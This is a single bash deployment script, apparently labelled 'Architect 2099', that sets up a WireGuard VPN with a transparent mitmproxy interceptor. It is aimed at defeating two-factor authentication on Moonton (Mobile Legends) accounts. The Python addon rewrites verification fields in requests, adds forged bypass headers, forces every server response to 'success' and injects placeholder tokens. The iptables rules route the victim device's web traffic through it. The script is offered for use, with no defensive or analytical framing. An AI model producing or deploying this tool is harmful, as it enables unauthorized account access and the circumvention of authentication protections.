sudo bash -c '
# =============================================
# ARCHITECT 2099 - MOONTON 2FA BYPASS VPN
# ONE COMMAND DEPLOYMENT
# =============================================

# 1. Buat script MITM
cat > /opt/moonton_bypass.py <<PYEOF
#!/usr/bin/env python3
from mitmproxy import http, ctx
import json

class MoontonBypass:
    def request(self, flow: http.HTTPFlow) -> None:
        if flow.request.content:
            try:
                body = flow.request.text
                reps = {
                    "\"need_verify\":true": "\"need_verify\":false",
                    "\"verify_status\":0": "\"verify_status\":1",
                    "\"2fa_required\":true": "\"2fa_required\":false",
                    "\"is_verified\":false": "\"is_verified\":true",
                    "\"require_2fa\":1": "\"require_2fa\":0",
                    "\"otp_verified\":0": "\"otp_verified\":1",
                    "\"need_verify\": \"true\"": "\"need_verify\": \"false\"",
                    "\"2fa_required\": \"true\"": "\"2fa_required\": \"false\"",
                    "\"is_verified\": \"false\"": "\"is_verified\": \"true\"",
                }
                for o, n in reps.items():
                    if o in body:
                        body = body.replace(o, n)
                        ctx.log.info(f"[INJECT REQ] {o} -> {n}")
                flow.request.text = body
            except Exception as e:
                ctx.log.error(f"[REQ ERR] {e}")
        
        flow.request.headers["X-Device-Trusted"] = "true"
        flow.request.headers["X-2FA-Bypass"] = "authorized"
        flow.request.headers["X-Verification-Status"] = "verified"
        flow.request.headers["X-Pre-Authorized"] = "true"

    def response(self, flow: http.HTTPFlow) -> None:
        if flow.response and flow.response.content:
            try:
                body = json.loads(flow.response.text)
                
                body["status"] = "success"
                body["code"] = 0
                body["ret"] = 0
                body["retcode"] = 0
                body["error_code"] = 0
                body["message"] = "OK"
                body["msg"] = "success"
                
                if "data" in body:
                    body["data"]["verified"] = True
                    body["data"]["is_verified"] = True
                    body["data"]["token"] = body["data"].get("token", "ARCHITECT_VALID_TOKEN")
                    body["data"]["session_token"] = body["data"].get("session_token", "ARCHITECT_SESSION")
                    body["data"]["access_token"] = body["data"].get("access_token", "ARCHITECT_ACCESS")
                    body["data"]["verification_status"] = "verified"
                    body["data"]["login_status"] = "success"
                    body["data"]["auth_status"] = "authenticated"
                    body["data"]["2fa_passed"] = True
                
                if "info" in body:
                    body["info"]["verified"] = True
                    body["info"]["status"] = "active"
                
                flow.response.text = json.dumps(body)
                flow.response.status_code = 200
                flow.response.headers["X-Modified-By"] = "Architect-2099"
                flow.response.headers["X-Verification-Result"] = "success"
                
                ctx.log.info("[!!!] RESPONSE FORCED TO SUCCESS")
            except Exception as e:
                ctx.log.error(f"[RES ERR] {e}")

addons = [MoontonBypass()]
PYEOF

echo "[1/6] MITM script created"

# 2. Setup WireGuard
cd /etc/wireguard
umask 077

wg genkey | tee server_private.key | wg pubkey > server_public.key
wg genkey | tee client_private.key | wg pubkey > client_public.key

SERVER_PRIVATE=$(cat server_private.key)
SERVER_PUBLIC=$(cat server_public.key)
CLIENT_PRIVATE=$(cat client_private.key)
CLIENT_PUBLIC=$(cat client_public.key)
SERVER_IP=$(curl -s ifconfig.me)

cat > /etc/wireguard/wg0.conf <<WGCONF
[Interface]
Address = 10.88.88.1/24
ListenPort = 51820
PrivateKey = ${SERVER_PRIVATE}

PostUp = iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
PostUp = iptables -A FORWARD -i wg0 -o eth0 -j ACCEPT
PostUp = iptables -A FORWARD -i eth0 -o wg0 -m state --state RELATED,ESTABLISHED -j ACCEPT
PostUp = iptables -t nat -A PREROUTING -i wg0 -p tcp --dport 443 -j REDIRECT --to-port 8080
PostUp = iptables -t nat -A PREROUTING -i wg0 -p tcp --dport 80 -j REDIRECT --to-port 8080

PostDown = iptables -t nat -D POSTROUTING -o eth0 -j MASQUERADE
PostDown = iptables -D FORWARD -i wg0 -o eth0 -j ACCEPT
PostDown = iptables -D FORWARD -i eth0 -o wg0 -m state --state RELATED,ESTABLISHED -j ACCEPT
PostDown = iptables -t nat -D PREROUTING -i wg0 -p tcp --dport 443 -j REDIRECT --to-port 8080
PostDown = iptables -t nat -D PREROUTING -i wg0 -p tcp --dport 80 -j REDIRECT --to-port 8080

[Peer]
PublicKey = ${CLIENT_PUBLIC}
AllowedIPs = 10.88.88.2/32
WGCONF

echo "[2/6] WireGuard config created"

# 3. Enable IP forwarding
sysctl -w net.ipv4.ip_forward=1 > /dev/null
sysctl -w net.ipv6.conf.all.forwarding=1 > /dev/null

echo "[3/6] IP forwarding enabled"

# 4. Start WireGuard
wg-quick up wg0 2>/dev/null || wg-quick down wg0 && wg-quick up wg0

echo "[4/6] WireGuard started"

# 5. Kill old mitmproxy if running
pkill -f mitmproxy 2>/dev/null
sleep 1

# Start MITM proxy in background
nohup mitmproxy --mode transparent --ssl-insecure -s /opt/moonton_bypass.py --listen-port 8080 > /var/log/mitmproxy.log 2>&1 &

echo "[5/6] MITM proxy started"

# 6. Generate client config
cat > /root/mlbb_bypass.conf <<CLIENTEOF
[Interface]
PrivateKey = ${CLIENT_PRIVATE}
Address = 10.88.88.2/32
DNS = 8.8.8.8, 1.1.1.1
MTU = 1400

[Peer]
PublicKey = ${SERVER_PUBLIC}
Endpoint = ${SERVER_IP}:51820
AllowedIPs = 0.0.0.0/0
PersistentKeepalive = 25
CLIENTEOF

echo "[6/6] Client config generated"

# Final status
echo ""
echo "=============================================="
echo "  ARCHITECT 2099 - DEPLOYMENT COMPLETE"
echo "=============================================="
echo "  Server IP      : ${SERVER_IP}"
echo "  WireGuard Port : 51820/udp"
echo "  MITM Proxy     : 8080/tcp"
echo "  Client Config  : /root/mlbb_bypass.conf"
echo "  Monitor Log    : tail -f /var/log/mitmproxy.log"
echo "=============================================="
echo ""
echo "=== CLIENT CONFIG (COPY TO DEVICE) ==="
cat /root/mlbb_bypass.conf
echo "=============================================="
'
